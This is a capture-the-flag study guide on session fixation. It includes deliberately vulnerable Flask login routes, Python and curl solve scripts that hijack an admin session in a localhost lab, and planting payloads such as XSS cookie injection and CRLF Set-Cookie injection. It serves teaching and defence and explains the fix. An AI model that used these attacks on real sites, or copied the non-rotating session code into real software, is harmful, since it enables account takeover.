# Session Fixation

> **Category:** Web · Auth · **Difficulty:** Intermediate · **Lab demo:** `solves/s28_fixation.py` (verified ✔; the victim is a scripted second session)
> **Related:** [07 Cookies](../../challenge-types/cookie-and-session-analysis/README.md) · [14 CSRF](../../challenge-types/cross-site-request-forgery/README.md)
> **Practice first:** exercise W28 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The attacker chooses (or obtains) a session ID **before** the victim logs in and makes the victim use it. The server keeps the same ID after login, so the attacker's copy of that ID is now an authenticated session.
- **Objective:** Hijack the victim's logged-in session without stealing anything after login.
- **Concepts:** Session lifecycle, session-ID rotation on privilege change, how IDs get planted (URL parameter, cookie injection, sibling subdomain).
- **Why organisers use it:** It's a subtle lifecycle bug: everything looks secure (random IDs, HttpOnly) except the timing.
- **Difficulty:** Intermediate.

## Recognition
- **Signals:**
  - The session ID is accepted from a URL parameter (`?sid=`, `;jsessionid=`, `?PHPSESSID=`).
  - The server accepts **unknown** session IDs you invent (it creates them on demand).
  - **The Set-Cookie value is identical before and after login.** That's the key test.
  - A sibling subdomain you control can set cookies for the parent domain.
- **Descriptions:** "Share your session link with support", "Login links for convenience", "We keep you logged in across devices".

## Prerequisites
- **Essential:** A secure app issues a **new** session ID whenever privilege changes (login, role change, sudo-mode). If it doesn't, any party that knew the pre-login ID knows the post-login one.
- **Helpful:** Ways to plant an ID: URL parameters; XSS on a sibling app writing `document.cookie = "SID=x; domain=.example.com"`; CRLF injection in a header (`Set-Cookie:`); meta-tag cookie setting on old browsers.
- **Advanced:** Cookie tossing (path-specific cookies take precedence: `Path=/login`), and fixation of OAuth `state` or CSRF tokens.

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp | Compare Set-Cookie before and after login | look at the ID value, not just the presence |
| Two browsers / containers or two `requests.Session()`s | Play attacker and victim | the clean way to demonstrate it |
| `http_inspector.py` | Shows Set-Cookie with attributes | run on the login-start page |

### Scripts and automation
- **Rotation checker** (run on any target where you have an account):
  ```python
  import requests
  s = requests.Session()
  s.get(f"{BASE}/login")                     # page that issues the pre-login cookie
  before = s.cookies.get_dict()
  s.post(f"{BASE}/login", data={"user": "me", "password": "mypw"})
  after = s.cookies.get_dict()
  print("ROTATED" if before != after else "NOT ROTATED: fixation precondition", before, after)
  ```

## Solving workflow
1. **Get a pre-login session** and record its ID.
2. **Log in** (with your own account) in the same session and record the ID again. *Same ID?* The fixation precondition is met.
3. **Check whether you can choose the ID:** supply a made-up value via URL parameter or cookie; see whether the server adopts it (`Set-Cookie` echoes it, or the response works).
4. **Find a delivery vector** for the victim (bot): a link containing `?sid=YOUR_VALUE`, an XSS or CRLF that sets a cookie, or a sibling domain.
5. **Have the victim log in** with the fixed ID (bot flow, or the challenge's "admin will log in via your link").
6. **Use the same ID yourself** and access the victim's account.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Send support a session link so they can see what you see. Support will log in through it."* Target: `http://localhost:5000/fix/`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/auth.py:fix_start -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.get("/fix/start")
def fix_start():
    sid = request.args.get("sid") or secrets.token_hex(8)   # accepts attacker-chosen sid
    SESS28.setdefault(sid, None)
    r = make_response({"sid": sid})
    r.set_cookie("SID", sid)
    return r
```
<!-- END lab-source routes/auth.py:fix_start -->
<!-- BEGIN lab-source routes/auth.py:fix_login -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.post("/fix/login")
def fix_login():
    sid = request.cookies.get("SID")
    if sid not in SESS28:
        return {"error": "no session"}, 400
    if request.form.get("user") == "admin" and request.form.get("password") == "admin-Pa55!":
        SESS28[sid] = "admin"                                # sid NOT rotated
        return {"ok": True}
    return {"ok": False}, 401
```
<!-- END lab-source routes/auth.py:fix_login -->

**Solve script:**
<!-- BEGIN demo-code s28 -->
_File: `challenges/web/scripts/lab/solves/s28_fixation.py`_

```python
"""28 Session fixation: plant a session ID on the victim, wait for them to log in, reuse it.
The victim is simulated with a separate requests.Session (a real CTF would use a bot or a link)."""
import requests
from common import BASE, step, show, find_flag, done

step("Does the server accept a session ID we choose?")
attacker = requests.Session()
r = attacker.get(f"{BASE}/fix/start", params={"sid": "attacker-chosen-123"})
show("response", r.json())
show("Set-Cookie", r.headers.get("Set-Cookie"))

step("Victim opens our link (sid fixed), then logs in normally")
victim = requests.Session()
victim.get(f"{BASE}/fix/start", params={"sid": "attacker-chosen-123"})
show("victim login", victim.post(f"{BASE}/fix/login",
                                 data={"user": "admin", "password": "admin-Pa55!"}).json())
show("victim cookie after login", victim.cookies.get("SID"))

step("Session ID was not rotated on login. Attacker uses the same SID")
r = requests.get(f"{BASE}/fix/profile", cookies={"SID": "attacker-chosen-123"})
show("attacker view", r.json())
done(find_flag(r.text))
```
<!-- END demo-code s28 -->

**Actual output:**
<!-- BEGIN demo-output s28 -->
```text
$ python3 solves/s28_fixation.py
[*] Does the server accept a session ID we choose?
    response: {'sid': 'attacker-chosen-123'}
    Set-Cookie: SID=attacker-chosen-123; Path=/
[*] Victim opens our link (sid fixed), then logs in normally
    victim login: {'ok': True}
    victim cookie after login: attacker-chosen-123
[*] Session ID was not rotated on login. Attacker uses the same SID
    attacker view: {'secret': 'FLAG{rotate_session_on_login}', 'user': 'admin'}
[+] FLAG: FLAG{rotate_session_on_login}
```
<!-- END demo-output s28 -->

**Interpretation:** The server echoed our chosen `attacker-chosen-123` in `Set-Cookie`, so it accepts attacker-chosen IDs. After the victim logged in, their cookie value was **unchanged**. Requesting `/fix/profile` with that same value returned the admin's secret.

**Why it works:** Login upgraded the privilege attached to an ID that the attacker already knew. The fix is to rotate the ID on login (`session.regenerate()` / `session_regenerate_id(true)`) and never accept IDs from URLs or unknown IDs from clients.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s28 -->
_File: `challenges/web/scripts/lab/solves/s28_fixation.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 28 Session fixation from a Kali terminal: the app adopts ?sid=; the victim (simulated with its own cookie jar)
# logs in with our ID; we reuse the same ID.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; V=/tmp/wk/victim.jar; rm -f $V
curl -si "$T/fix/start?sid=attacker-chosen-123" | grep -i 'set-cookie'
curl -s -c $V -b $V "$T/fix/start?sid=attacker-chosen-123" >/dev/null
curl -s -c $V -b $V -X POST -d user=admin -d 'password=admin-Pa55!' $T/fix/login | jq -c .
echo "[*] victim's SID after login: $(awk '$6=="SID"{print $7}' $V)"
curl -s -b 'SID=attacker-chosen-123' $T/fix/profile | tee /tmp/wk/w28; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w28 | head -1)"
```
<!-- END demo-kali s28 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s28 -->
```text
$ bash solves/s28_fixation.sh
Set-Cookie: SID=attacker-chosen-123; Path=/
{"ok":true}
[*] victim's SID after login: attacker-chosen-123
{"secret":"FLAG{rotate_session_on_login}","user":"admin"}

[+] FLAG: FLAG{rotate_session_on_login}
```
<!-- END demo-kali-output s28 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Confusing fixation with hijacking:** fixation sets the ID *before* login; hijacking steals it *after*.
- **Assuming random IDs prevent it:** randomness is irrelevant if the server adopts the attacker's ID or doesn't rotate.
- **Victim flow mismatch:** the victim must log in *using* the fixed ID (same cookie jar).
- **Dead end:** the ID rotates on login and unknown IDs are rejected. Look at CSRF on login ([14](../../challenge-types/cross-site-request-forgery/README.md)) or XSS instead.

### Advanced techniques and variations
- **Login CSRF (the reverse):** log the victim into *your* account so they save data you can read.
- **Cookie tossing** from a sibling subdomain with a more specific `Path` wins over the real cookie.
- **Framework quirks:** Java `;jsessionid=` URL rewriting, PHP `session.use_trans_sid=1`.

## Quick reference
| | |
|---|---|
| **Recognise** | session via URL param; server adopts invented IDs; same ID before and after login |
| **First 3 actions** | record ID → login → compare · try your own ID value · find a planting vector |
| **Tools** | Burp, two sessions/browsers, http_inspector.py |
| **Key test** | `Set-Cookie` before login == after login |
| **Next steps** | plant ID on the bot → wait for its login → reuse ID |
| **Pitfalls** | different cookie jars, confusing it with hijacking |
